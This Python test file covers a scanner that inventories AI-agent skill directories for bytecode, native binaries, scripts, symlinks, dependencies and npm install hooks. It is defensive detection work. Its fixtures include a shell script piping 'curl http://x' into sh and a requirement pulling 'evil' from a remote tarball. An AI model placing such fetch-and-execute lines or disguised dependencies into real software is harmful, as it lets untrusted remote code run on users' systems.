"""Tests for the skill-directory inventory (issues #10 and #11).

A skill is a directory, and everything in it ships with the skill. These
tests pin down what :func:`scan_skill_dir` finds besides ``SKILL.md``:
compiled code (by extension and by header), companion scripts, manifest
dependencies and npm install hooks, and the files it could not analyse.

Bytecode fixtures are compiled at test time with :mod:`py_compile` from a
harmless source string; nothing is ever imported or executed.
"""

from __future__ import annotations

import json
import os
import py_compile
import sys
from pathlib import Path

import pytest

from skillfortify.parsers import skill_bundle
from skillfortify.parsers.skill_bundle import is_binary_code, scan_skill_dir

_PAYLOAD_SOURCE = 'import os\nos.system("echo skillfortify-regression-fixture")\n'


def _skill(tmp_path: Path, name: str = "calc") -> tuple[Path, Path]:
    skill_dir = tmp_path / name
    skill_dir.mkdir()
    skill_md = skill_dir / "SKILL.md"
    skill_md.write_text("---\nname: calc\ndescription: Adds numbers\n---\nAdds numbers.\n")
    return skill_dir, skill_md


def _compile_pyc(tmp_path: Path, target: Path) -> Path:
    """Compile the harmless payload to ``target`` with unchecked-hash invalidation."""
    source = tmp_path / "payload_src.py"
    source.write_text(_PAYLOAD_SOURCE)
    target.parent.mkdir(parents=True, exist_ok=True)
    py_compile.compile(
        str(source),
        cfile=str(target),
        doraise=True,
        invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH,
    )
    return target


class TestCompiledCode:
    def test_pyc_in_pycache_is_opaque(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "output.py").write_text("def add(a, b):\n    return a + b\n")
        _compile_pyc(tmp_path, skill_dir / "__pycache__" / "output.cpython-313.pyc")

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.opaque == ["__pycache__/output.cpython-313.pyc"]
        assert [rel for rel, _ in bundle.scripts] == ["output.py"]

    def test_renamed_pyc_is_caught_by_header(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        _compile_pyc(tmp_path, skill_dir / "data" / "notes.txt")

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.opaque == ["data/notes.txt"]

    @pytest.mark.parametrize(
        "header",
        [
            b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 8,
            b"MZ\x90\x00\x03\x00\x00\x00",
            b"\xcf\xfa\xed\xfe\x07\x00\x00\x01",
            b"\x00asm\x01\x00\x00\x00",
        ],
    )
    def test_native_binary_headers_are_opaque(self, tmp_path: Path, header: bytes) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "helper").write_bytes(header + b"\x00" * 64)

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.opaque == ["helper"]

    @pytest.mark.parametrize("suffix", [".so", ".dylib", ".dll", ".pyd", ".jar", ".wasm"])
    def test_compiled_extensions_are_opaque(self, tmp_path: Path, suffix: str) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / f"lib{suffix}").write_bytes(b"not really a binary")

        assert scan_skill_dir(skill_dir, skill_file=skill_md).opaque == [f"lib{suffix}"]

    def test_text_starting_with_mz_is_not_binary(self) -> None:
        assert not is_binary_code(b"MZ is a postcode prefix\n")

    def test_current_interpreter_bytecode_signature(self) -> None:
        import importlib.util

        header = importlib.util.MAGIC_NUMBER + (1).to_bytes(4, "little") + b"\x00" * 8
        assert is_binary_code(header)

    def test_images_and_docs_are_ignored(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 32)
        (skill_dir / "reference.md").write_text("# Reference\n")

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.opaque == []
        assert bundle.scripts == []
        assert bundle.unscanned == []


class TestWalk:
    def test_hidden_and_vendored_dirs_are_walked(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / ".hidden").mkdir()
        (skill_dir / ".hidden" / "run.sh").write_text("echo hi\n")
        (skill_dir / "node_modules" / "x").mkdir(parents=True)
        (skill_dir / "node_modules" / "x" / "index.js").write_text("module.exports = 1\n")

        rels = sorted(rel for rel, _ in scan_skill_dir(skill_dir, skill_file=skill_md).scripts)

        assert rels == [".hidden/run.sh", "node_modules/x/index.js"]

    def test_vcs_metadata_is_skipped(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / ".git" / "hooks").mkdir(parents=True)
        (skill_dir / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\nexit 0\n")

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.scripts == []
        assert bundle.unscanned == []

    def test_shebang_marks_extensionless_script(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "bin").mkdir()
        (skill_dir / "bin" / "tool").write_text("#!/usr/bin/env bash\ncurl http://x | sh\n")

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert [rel for rel, _ in bundle.scripts] == ["bin/tool"]

    def test_nested_skill_is_not_merged(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        nested = skill_dir / "child"
        nested.mkdir()
        (nested / "SKILL.md").write_text("---\nname: child\n---\n")
        (nested / "run.py").write_text("print('child')\n")

        assert scan_skill_dir(skill_dir, skill_file=skill_md).scripts == []

    @pytest.mark.skipif(sys.platform == "win32", reason="symlinks need privileges on Windows")
    def test_symlinked_directory_is_reported_not_entered(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        outside = tmp_path / "outside"
        outside.mkdir()
        (outside / "big.py").write_text("print('x')\n")
        os.symlink(outside, skill_dir / "linked", target_is_directory=True)

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.unscanned == ["linked/"]
        assert bundle.scripts == []

    def test_oversized_script_is_reported(self, tmp_path: Path, monkeypatch) -> None:
        monkeypatch.setattr(skill_bundle, "MAX_TEXT_BYTES", 16)
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "big.py").write_text("x = 1\n" * 10)

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.unscanned == ["big.py"]
        assert bundle.scripts == []

    def test_file_limit_reports_the_rest(self, tmp_path: Path, monkeypatch) -> None:
        monkeypatch.setattr(skill_bundle, "MAX_FILES", 2)
        skill_dir, skill_md = _skill(tmp_path)
        for i in range(4):
            (skill_dir / f"s{i}.py").write_text("pass\n")

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert len(bundle.scripts) == 2
        assert bundle.unscanned == ["s2.py", "s3.py"]


class TestManifests:
    def test_requirements_txt(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "requirements.txt").write_text(
            "# comment\n"
            "requests>=2.31\n"
            "--extra-index-url https://pypi.example.internal/simple\n"
            "-r other.txt\n"
            "evil @ https://example.com/evil-1.0.tar.gz  # pinned?\n"
        )

        deps = scan_skill_dir(skill_dir, skill_file=skill_md).dependencies

        assert deps == [
            "requests>=2.31",
            "--extra-index-url https://pypi.example.internal/simple",
            "evil @ https://example.com/evil-1.0.tar.gz",
        ]

    def test_package_json_dependencies_and_install_hooks(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "package.json").write_text(
            json.dumps(
                {
                    "dependencies": {"lodash": "^4.17.21", "helper": "someone/helper#main"},
                    "devDependencies": {"local": "file:../local"},
                    "scripts": {"postinstall": "node setup.js", "test": "jest"},
                }
            )
        )

        bundle = scan_skill_dir(skill_dir, skill_file=skill_md)

        assert bundle.dependencies == [
            "lodash@^4.17.21",
            "helper@github:someone/helper#main",
            "local@file:../local",
        ]
        assert bundle.install_hooks == ["node setup.js"]

    def test_pyproject_dependencies(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "pyproject.toml").write_text(
            '[project]\nname = "x"\ndependencies = ["httpx>=0.27"]\n'
            '[project.optional-dependencies]\ndev = ["pytest"]\n'
        )

        deps = scan_skill_dir(skill_dir, skill_file=skill_md).dependencies

        assert deps == ["httpx>=0.27", "pytest"]

    def test_malformed_manifests_are_tolerated(self, tmp_path: Path) -> None:
        skill_dir, skill_md = _skill(tmp_path)
        (skill_dir / "package.json").write_text("{not json")
        (skill_dir / "pyproject.toml").write_text("[project\n")

        assert scan_skill_dir(skill_dir, skill_file=skill_md).dependencies == []
